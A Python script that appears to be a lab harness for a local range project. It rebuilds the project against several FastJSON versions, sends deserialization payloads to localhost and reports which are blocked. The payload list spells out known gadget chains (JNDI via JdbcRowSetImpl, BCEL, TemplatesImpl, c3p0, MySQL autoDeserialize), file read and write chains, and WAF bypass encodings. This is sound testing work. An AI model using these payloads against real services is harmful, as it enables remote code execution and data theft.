#!/usr/bin/env python3
"""
FastJSON POC 可用性测试脚本

自动切换 pom.xml 中的 FastJSON 版本，编译、启动服务、
发送每个 POC 到对应端点，根据响应判断 POC 是否被拦截/通过。

用法:
    python test_pocs.py

输出: fastjson_compatibility_matrix.md (兼容性矩阵报告)
"""

import os, sys, json, time, subprocess, re, socket, shutil
from xml.etree import ElementTree as ET

PROJECT = r"<LEGACY_PROJECT_ROOT>"
POM = os.path.join(PROJECT, "pom.xml")
BACKUP = os.path.join(PROJECT, "pom.xml.bak")
LOG = os.path.join(PROJECT, "test_results.json")

# ====== 要测试的 FastJSON 版本 ======
VERSIONS = ["1.2.24", "1.2.47", "1.2.68", "1.2.83"]

# ====== 待测 POC 定义（从 login.html 的 SCENARIOS 中提取） ======
POCS = [
    # (名称, 端点, 请求体)
    # -- 版本探测 --
    ("detect-autoCloseable",  "/api/raw",    '{"@type":"java.lang.AutoCloseable"}'),
    ("detect-dnslog",         "/api/parse",  '[{"@type":"java.lang.Class","val":"java.io.ByteArrayOutputStream"},{"@type":"java.io.ByteArrayOutputStream"},{"@type":"java.net.InetSocketAddress"{"address":,"val":"test.dnslog.cn"}}]'),
    ("detect-err",            "/api/login",  '{"name":"hello", "age":2}'),
    ("detect-Inet4Address",   "/api/parse",  '{"@type":"java.net.Inet4Address","val":"test.dnslog.cn"}'),
    # -- 依赖探测 --
    ("dep-Character",         "/api/raw",    '{"x":{"@type":"java.lang.Character"{"@type":"java.lang.Class","val":"org.springframework.web.bind.annotation.RequestMapping"}}}'),
    # -- <=1.2.24 --
    ("v124-jndi",             "/api/jndi",   '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1/Test","autoCommit":true}'),
    ("v124-bcel",             "/api/bcel",   '{"x":{"@type":"org.apache.tomcat.dbcp.dbcp2.BasicDataSource","driverClassLoader":{"@type":"com.sun.org.apache.bcel.internal.util.ClassLoader"},"driverClassName":"$$BCEL$$BAD"}}'),
    ("v124-templates",        "/api/templates", '{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["BAD"],"_name":"test","_tfactory":{},"_outputProperties":{}}'),
    # -- <=1.2.47 --
    ("v147-jndi-bypass",      "/api/parse",  '{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1/Test","autoCommit":true}}'),
    ("v147-bcel-bypass",      "/api/parse",  '{"name":{"@type":"java.lang.Class","val":"org.apache.tomcat.dbcp.dbcp2.BasicDataSource"},"x":{"name":{"@type":"java.lang.Class","val":"com.sun.org.apache.bcel.internal.util.ClassLoader"},"y":{"@type":"com.alibaba.fastjson.JSONObject","c":{"@type":"org.apache.tomcat.dbcp.dbcp2.BasicDataSource","driverClassLoader":{"@type":"com.sun.org.apache.bcel.internal.util.ClassLoader"},"driverClassName":"$$BCEL$$BAD","$ref":"$.x.y.c.connection"}}}}'),
    ("v147-c3p0",             "/api/parse",  '{"a":{"@type":"java.lang.Class","val":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource"},"b":{"@type":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource","userOverridesAsString":"HexAsciiSerializedMap:00;"}}'),
    # -- <=1.2.68 --
    ("v168-readfile",         "/api/parse",  '{"abc":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"file:///C:/Windows/win.ini"},"charsetName":"UTF-8","bufferSize":1024},"boms":[{"charsetName":"UTF-8","bytes":[114]}]},"address":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.CharSequenceReader","charSequence":{"@type":"java.lang.String"{"$ref":"$.abc.BOM[0]"},"start":0,"end":0}}}'),
    ("v168-write",            "/api/parse",  '{"@type":"java.lang.AutoCloseable","@type":"sun.rmi.server.MarshalOutputStream","out":{"@type":"java.util.zip.InflaterOutputStream","out":{"@type":"java.io.FileOutputStream","file":"<USER_HOME>/AppData/Local/Temp/fj_test_write.tmp","append":false},"infl":{"input":"eJzLSM3JyVcIzy/KSwQAAL0HCTk=","limit":7},"bufLen":1048576},"protocolVersion":1}'),
    ("v168-mysql",            "/api/parse",  '{"@type":"java.lang.AutoCloseable","@type":"com.mysql.jdbc.JDBC4Connection","hostToConnectTo":"127.0.0.1","portToConnectTo":1,"info":{"user":"test","password":"pass","maxAllowedPacket":"655360","statementInterceptors":"com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor","autoDeserialize":"true","NUM_HOSTS":"1"},"databaseToConnectTo":"dbname","url":""}'),
    # -- <=1.2.80 --
    ("v180-groovy",           "/api/parse",  '{"@type":"java.lang.Exception","@type":"org.codehaus.groovy.control.CompilationFailedException","unit":{}}'),
    ("v180-aspectj",          "/api/parse",  '{"@type":"java.lang.Exception","@type":"org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException"}'),
    # -- WAF bypass --
    ("waf-unicode",           "/api/parse",  '{"\\u0040\\u0074\\u0079\\u0070\\u0065":"com.sun.rowset.JdbcRowSetImpl","\\u0064\\u0061\\u0074\\u0061\\u0053\\u006f\\u0075\\u0072\\u0063\\u0065\\u004e\\u0061\\u006d\\u0065":"ldap://127.0.0.1:1/Test","\\u0061\\u0075\\u0074\\u006f\\u0043\\u006f\\u006d\\u006d\\u0069\\u0074":true}'),
    ("waf-underscore",        "/api/parse",  '{"@type":"com.sun.rowset.JdbcRowSetImpl","d_a_t_a_S_o_u_r_c_e_N_a_m_e":"ldap://127.0.0.1:1/Test","a-u-t-o-C-o-m-m-i-t":true}'),
]

def port_in_use(port=7070):
    """检查端口是否被占用"""
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        return s.connect_ex(('127.0.0.1', port)) == 0

def update_pom_version(version):
    """修改 pom.xml 中的 fastjson.version (正则替换)"""
    shutil.copy2(POM, BACKUP)
    with open(POM, 'r', encoding='utf-8') as f:
        content = f.read()
    content = re.sub(r'(<fastjson\.version>)([^<]+)(</fastjson\.version>)',
                     r'\g<1>' + version + r'\g<3>', content)
    with open(POM, 'w', encoding='utf-8') as f:
        f.write(content)
    print(f"  [pom] fastjson.version -> {version}")

def restore_pom():
    """恢复 pom.xml"""
    if os.path.exists(BACKUP):
        shutil.copy2(BACKUP, POM)
        os.remove(BACKUP)

def build():
    """编译项目"""
    print("  [build] mvn clean compile ...")
    r = subprocess.run(
        ["<MAVEN_HOME>/bin/mvn.cmd", "clean", "compile", "-DskipTests", "-q"],
        cwd=PROJECT, capture_output=True, text=True, timeout=120
    )
    if r.returncode != 0:
        print(f"  [build] FAILED:\n{r.stderr}")
    return r.returncode == 0

def start_server():
    """启动 Spring Boot (后台)"""
    # 先 kill 已有进程
    subprocess.run(["taskkill","/F","/IM","java.exe"],capture_output=True,shell=True)
    subprocess.run(
        ["<MAVEN_HOME>/bin/mvn.cmd", "spring-boot:run", "-q"],
        cwd=PROJECT, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )

import subprocess, time, urllib.request, urllib.error

def wait_for_server(timeout=30):
    """等待服务启动"""
    for i in range(timeout):
        try:
            r = urllib.request.urlopen("http://localhost:7070/api/info", timeout=3)
            if r.status == 200:
                return True
        except:
            time.sleep(1)
    return False

def stop_server():
    """停止服务"""
    subprocess.run(["taskkill","/F","/IM","java.exe"],capture_output=True,shell=True)
    time.sleep(2)

def send_poc(url, body):
    """发送 POC 并返回响应"""
    data = body.encode('utf-8')
    req = urllib.request.Request(f"http://localhost:7070{url}", data=data,
                                 headers={'Content-Type':'application/json'})
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return json.loads(r.read().decode('utf-8'))
    except urllib.error.HTTPError as e:
        return {"success": False, "message": f"HTTP {e.code}"}
    except Exception as e:
        return {"success": False, "message": str(e)}

def classify_result(poc_name, resp, version):
    """
    分类 POC 测试结果:
      - BLOCKED: autoType 被拦截 / deny
      - PASSED: 类被成功实例化（存在潜在漏洞）
      - ERROR: 其他错误
    """
    msg = json.dumps(resp, ensure_ascii=False)
    succ = resp.get("success", False)

    # 检测成功（类被实例化）
    if succ:
        parsed = resp.get("parsedType", "")
        # TemplatesImpl/BCEL/JdbcRowSetImpl 等成功实例化
        if any(kw in msg for kw in ["JdbcRowSetImpl", "BasicDataSource", "TemplatesImpl",
                                     "BOMInputStream", "FileOutputStream", "Groovy",
                                     "CompilationFailedException", "SourceTypeCollisionException",
                                     "JDBC4Connection", "WrapperConnectionPoolDataSource"]):
            return "✅ PASSED", "类被成功实例化"
        # 一般成功
        if "parsedType" in resp:
            return "✅ PASSED", f"解析类型: {resp['parsedType']}"
        return "✅ PASSED", "解析成功"

    # 检测被拦截
    if any(kw in msg for kw in ["autoType is not support", "autoType not support",
                                  "deny", "not support", "autoType", "not found",
                                  "cannot be cast", "ClassLoader", "ClassNotFoundException"]):
        if "autoType" in msg or "deny" in msg or "not support" in msg:
            return "🔒 BLOCKED", "autoType 被拦截"
        if "ClassNotFoundException" in msg or "not found" in msg:
            return "🔒 BLOCKED", "类不存在"
        if "cannot be cast" in msg:
            return "🔒 BLOCKED", "类型转换拦截"
        return "🔒 BLOCKED", "被拦截"

    # 连接/运行错误（类被加载但后续操作失败 - 依然算通过）
    if any(kw in msg for kw in ["Connection refused", "connect", "timeout",
                                  "FileNotFound", "StreamClosed", "EOFException",
                                  "SAXException", "IOException"]):
        return "✅ PASSED", f"类已加载，连接/IO 错误: {resp.get('errorType','')}"

    return "❓ UNKNOWN", msg[:200]

def main():
    print("=" * 60)
    print("FastJSON POC 兼容性测试")
    print("=" * 60)

    all_results = {}

    for ver in VERSIONS:
        print(f"\n--- 测试版本: fastjson {ver} ---")

        # 1. 修改 pom.xml
        update_pom_version(ver)

        # 2. 编译
        if not build():
            print(f"  [SKIP] 版本 {ver} 编译失败，跳过")
            all_results[ver] = {p[0]: ("❌ ERROR", f"编译失败") for p in POCS}
            continue

        # 3. 停止旧服务 + 启动新服务
        # 由于 mvn spring-boot:run 在前台阻塞，我们用启动jar的方式
        stop_server()

        # 先打包出 jar
        subprocess.run(["<MAVEN_HOME>/bin/mvn.cmd", "package", "-DskipTests", "-q"],
                       cwd=PROJECT, capture_output=True, timeout=120)
        # 启动 jar (后台进程)
        jar = os.path.join(PROJECT, "target", "fastjson-rangefield-1.0.0.jar")
        proc = subprocess.Popen(
            ["java", "-jar", jar],
            cwd=PROJECT, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )

        if not wait_for_server():
            print(f"  [SKIP] 服务启动超时，跳过")
            proc.kill()
            all_results[ver] = {p[0]: ("❌ ERROR", "服务启动超时") for p in POCS}
            restore_pom()
            continue

        print("  [server] 服务已就绪")

        # 4. 逐个发送 POC
        ver_results = {}
        for name, ep, body in POCS:
            try:
                resp = send_poc(ep, body)
            except Exception as e:
                ver_results[name] = ("❌ ERROR", str(e))
                continue
            status, detail = classify_result(name, resp, ver)
            ver_results[name] = (status, detail)
            # 显示缩略结果
            icon = "P" if "✅" in status else ("B" if "🔒" in status else "?")
            print(f"    {icon} {name:25s} → {status}")

        all_results[ver] = ver_results

        # 5. 停止服务
        proc.terminate()
        proc.wait(10)
        stop_server()

    # 6. 恢复 pom.xml
    restore_pom()

    # 7. 生成报告
    generate_report(all_results)
    print(f"\n{'='*60}")
    print(f"测试完成！报告: fastjson_compatibility_matrix.md")
    print(f"{'='*60}")

def generate_report(results):
    """生成 Markdown 兼容性矩阵"""
    lines = []
    lines.append("# FastJSON POC 兼容性矩阵\n")
    lines.append(f"| POC | {' | '.join(VERSIONS)} |\n")
    lines.append(f"|{':---|' * (len(VERSIONS)+1)}\n")

    poc_names = [p[0] for p in POCS]
    for name in poc_names:
        row = [f"`{name}`"]
        for ver in VERSIONS:
            status, detail = results.get(ver, {}).get(name, ("-", ""))
            emoji = "✅" if "PASSED" in status else ("🔒" if "BLOCKED" in status else "❌")
            row.append(f"{emoji}")
        lines.append(f"| {' | '.join(row)} |\n")

    # 详细记录
    lines.append("\n## 详细结果\n")
    for ver in VERSIONS:
        lines.append(f"\n### fastjson {ver}\n")
        lines.append("| POC | 结果 | 详情 |\n")
        lines.append("|:---|:---|:---|\n")
        for name in poc_names:
            status, detail = results.get(ver, {}).get(name, ("-", ""))
            lines.append(f"| `{name}` | {status} | {detail} |\n")

    with open(os.path.join(PROJECT, "fastjson_compatibility_matrix.md"),
              "w", encoding="utf-8") as f:
        f.writelines(lines)

if __name__ == "__main__":
    main()



